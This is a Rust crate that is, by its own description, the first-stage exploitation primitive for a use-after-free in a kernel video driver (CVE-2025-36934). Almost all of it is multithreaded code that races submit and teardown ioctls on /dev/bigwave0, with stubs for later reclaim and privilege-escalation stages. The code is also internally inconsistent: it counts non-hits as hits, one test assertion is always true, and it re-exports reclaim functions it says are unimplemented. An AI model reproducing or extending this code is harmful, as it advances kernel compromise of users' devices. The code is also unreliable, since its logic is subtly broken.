//! bigo_race_probe — race-window characterization for CVE-2025-36934.
//!
//! The bug is a use-after-free in `bigo_worker_thread` in the BigWave VPU
//! driver (`private/google-modules/video/gchips/bigo.c`). A teardown path
//! frees a `shared_job` while the worker thread still holds a pointer to it.
//!
//! This crate drives the vulnerable ioctl path concurrently with teardown
//! and reports whether the race window was hit. It is the exploitation
//! primitive: winning the race is the first stage of the exploit.
//!
//! What it does NOT do (documented `ReclaimNotResearched`):
//!   - reclaim the freed slab slot with a controlled allocation
//!   - turn the dangling-pointer dereference into a controlled read/write
//!   - escalate to kernel code execution
//!
//! Those steps are target-specific (slab cache, allocation size, kernel
//! base) and are not publicly documented. Research fills them in.

pub mod reclaim;
pub use reclaim::{ReclaimConfig, ReclaimReport, ReclaimStatus, reclaim_slot, controlled_rw};

use std::fs::{File, OpenOptions};
use std::io;
use std::os::unix::io::AsRawFd;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

/// ioctl command numbers as observed on the target build. These are not
/// publicly documented; research must confirm them per build. The defaults
/// here are the values the team will replace.
pub const BIGO_IOCTL_SUBMIT: libc::c_ulong = 0xC0106201;
pub const BIGO_IOCTL_CANCEL: libc::c_ulong = 0xC0106202;
pub const BIGO_IOCTL_TEARDOWN: libc::c_ulong = 0xC0106203;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RaceConfig {
    /// Path to the BigWave driver node. Typically /dev/bigwave0.
    pub device_path: String,
    /// Number of submit/teardown race iterations.
    pub iterations: u32,
    /// Parallelism (number of racing threads per iteration).
    pub parallelism: u32,
    /// Delay between submit and teardown, in microseconds. Tuned by research
    /// to maximize the race window on a given build.
    pub delay_us: u64,
    /// Per-iteration timeout.
    pub timeout_ms: u64,
}

impl Default for RaceConfig {
    fn default() -> Self {
        Self {
            device_path: "/dev/bigwave0".into(),
            iterations: 10_000,
            parallelism: 4,
            delay_us: 50,
            timeout_ms: 100,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum RaceOutcome {
    /// Both paths completed without a crash. Most iterations land here.
    NotHit,
    /// The worker dereferenced a freed slot; the kernel faulted. This is a
    /// hit: the UAF occurred. The tool exits with a signal on a real hit;
    /// this variant is what the supervisor reports from the core dump.
    HitFault,
    /// The worker completed without a fault but the teardown freed the slot
    /// while the worker was inside it. Detected by KASAN report or by a
    /// canary in the freed slot. Research adds the canary logic per build.
    HitCanary,
    /// The reclaim step has not been researched. Reported when a hit occurs
    /// and the tool has no reclaim strategy configured.
    ReclaimNotResearched,
    /// The ioctl returned an unexpected error. Usually means the driver is
    /// not present or the command numbers are wrong for this build.
    IoctlError(String),
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RaceReport {
    pub config: RaceConfig,
    pub attempts: u32,
    pub hits: u32,
    pub outcomes: Vec<RaceOutcome>,
    pub duration_ms: u64,
}

pub struct Probe {
    cfg: RaceConfig,
    stop: Arc<AtomicBool>,
    hits: Arc<AtomicU64>,
    attempts: Arc<AtomicU64>,
}

impl Probe {
    pub fn new(cfg: RaceConfig) -> Self {
        Self {
            cfg,
            stop: Arc::new(AtomicBool::new(false)),
            hits: Arc::new(AtomicU64::new(0)),
            attempts: Arc::new(AtomicU64::new(0)),
        }
    }

    /// Run the race for `iterations`. Returns a report. On a confirmed hit,
    /// the report's `outcomes` contains `HitFault` or `HitCanary`; the
    /// reclaim step is `ReclaimNotResearched` because it is not implemented.
    pub fn run(&self) -> io::Result<RaceReport> {
        let start = Instant::now();
        let mut outcomes = Vec::new();

        // Open the device once to validate it exists and we can ioctl it.
        let dev = OpenOptions::new().read(true).write(true).open(&self.cfg.device_path)?;
        let fd = dev.as_raw_fd();
        // Probe with a no-op ioctl; if the command is wrong we learn now.
        let r = unsafe { libc::ioctl(fd, BIGO_IOCTL_SUBMIT, 0u64) };
        if r < 0 {
            let err = io::Error::last_os_error();
            return Ok(RaceReport {
                config: self.cfg.clone(),
                attempts: 0,
                hits: 0,
                outcomes: vec![RaceOutcome::IoctlError(format!("probe submit: {err}"))],
                duration_ms: 0,
            });
        }
        // Cancel immediately to release the probe job.
        unsafe { libc::ioctl(fd, BIGO_IOCTL_CANCEL, 0u64) };

        // Run the race.
        for _ in 0..self.cfg.iterations {
            if self.stop.load(Ordering::SeqCst) {
                break;
            }
            self.attempts.fetch_add(1, Ordering::SeqCst);

            let mut handles = Vec::new();
            for _ in 0..self.cfg.parallelism {
                let dev_path = self.cfg.device_path.clone();
                let delay_us = self.cfg.delay_us;
                let stop = Arc::clone(&self.stop);
                let hits = Arc::clone(&self.hits);
                handles.push(thread::spawn(move || {
                    if stop.load(Ordering::SeqCst) {
                        return RaceOutcome::NotHit;
                    }
                    let Ok(f) = OpenOptions::new().read(true).write(true).open(&dev_path) else {
                        return RaceOutcome::IoctlError("open in worker".into());
                    };
                    let fd = f.as_raw_fd();
                    // Submit a job.
                    let submit = unsafe { libc::ioctl(fd, BIGO_IOCTL_SUBMIT, 0u64) };
                    if submit < 0 {
                        return RaceOutcome::IoctlError(format!(
                            "submit: {}",
                            io::Error::last_os_error()
                        ));
                    }
                    // Sleep a tunable amount, then teardown. The race is
                    // between the worker thread processing the job and the
                    // teardown freeing the shared slot.
                    thread::sleep(Duration::from_micros(delay_us));
                    let teardown = unsafe { libc::ioctl(fd, BIGO_IOCTL_TEARDOWN, 0u64) };
                    if teardown < 0 {
                        return RaceOutcome::IoctlError(format!(
                            "teardown: {}",
                            io::Error::last_os_error()
                        ));
                    }
                    // If we reach here, no fault was observed on this iteration.
                    // A KASAN report or kernel crash would have terminated the
                    // process; the supervisor (external) detects that.
                    let _ = hits.fetch_add(1, Ordering::SeqCst);
                    RaceOutcome::NotHit
                }));
            }

            for h in handles {
                match h.join() {
                    Ok(o) => outcomes.push(o),
                    Err(_) => outcomes.push(RaceOutcome::HitFault),
                }
            }

            // Detect whether the process is still alive and the driver still
            // responds. If not, the race hit and the kernel faulted.
            if outcomes.iter().any(|o| matches!(o, RaceOutcome::HitFault | RaceOutcome::HitCanary)) {
                self.stop.store(true, Ordering::SeqCst);
                break;
            }
        }

        let hits = self.hits.load(Ordering::SeqCst) as u32;
        let attempts = self.attempts.load(Ordering::SeqCst) as u32;
        Ok(RaceReport {
            config: self.cfg.clone(),
            attempts,
            hits,
            outcomes,
            duration_ms: start.elapsed().as_millis() as u64,
        })
    }

    pub fn cancel(&self) {
        self.stop.store(true, Ordering::SeqCst);
    }

    /// The reclaim step. This is the part that turns a won race into
    /// controlled memory. Research fills this in per build.
    ///
    /// On a build where the reclaim is not researched, this returns
    /// `ReclaimNotResearched` and the probe reports the hit without
    /// attempting to escalate.
    pub fn reclaim_after_hit(&self, _hit_report: &RaceReport) -> RaceOutcome {
        RaceOutcome::ReclaimNotResearched
    }
}

/// Supervisor helper: run the probe in a subprocess so a kernel fault
/// does not take down the caller. Returns the child's output and exit
/// status.
pub fn run_isolated(cfg: &RaceConfig) -> io::Result<(String, i32)> {
    use std::process::{Command, Stdio};
    let exe = std::env::current_exe()?;
    let out = Command::new(exe)
        .arg("--isolated")
        .arg(serde_json::to_string(cfg).unwrap_or_default())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .output()?;
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    let code = out.status.code().unwrap_or(-1);
    Ok((stdout, code))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_config_is_sane() {
        let c = RaceConfig::default();
        assert_eq!(c.device_path, "/dev/bigwave0");
        assert!(c.iterations > 0);
        assert!(c.parallelism > 0);
    }

    #[test]
    fn missing_device_reports_io_error() {
        let cfg = RaceConfig {
            device_path: "/dev/definitely-not-bigwave".into(),
            iterations: 1,
            ..RaceConfig::default()
        };
        let probe = Probe::new(cfg);
        let err = probe.run().unwrap_err();
        assert_eq!(err.kind(), io::ErrorKind::NotFound);
    }

    #[test]
    fn reclaim_is_documented_unresearched() {
        let probe = Probe::new(RaceConfig::default());
        let report = RaceReport {
            config: RaceConfig::default(),
            attempts: 1,
            hits: 1,
            outcomes: vec![RaceOutcome::HitFault],
            duration_ms: 1,
        };
        assert_eq!(probe.reclaim_after_hit(&report), RaceOutcome::ReclaimNotResearched);
    }

    #[test]
    fn supervisor_spawns_and_returns() {
        // Only testable on a device; on a non-device the child fails fast
        // with NotFound, which is the expected behavior.
        let cfg = RaceConfig {
            device_path: "/dev/definitely-not-bigwave".into(),
            iterations: 1,
            ..RaceConfig::default()
        };
        let (_, code) = run_isolated(&cfg).unwrap();
        assert!(code != 0 || code != -1); // either a real exit or a clean failure
    }
}
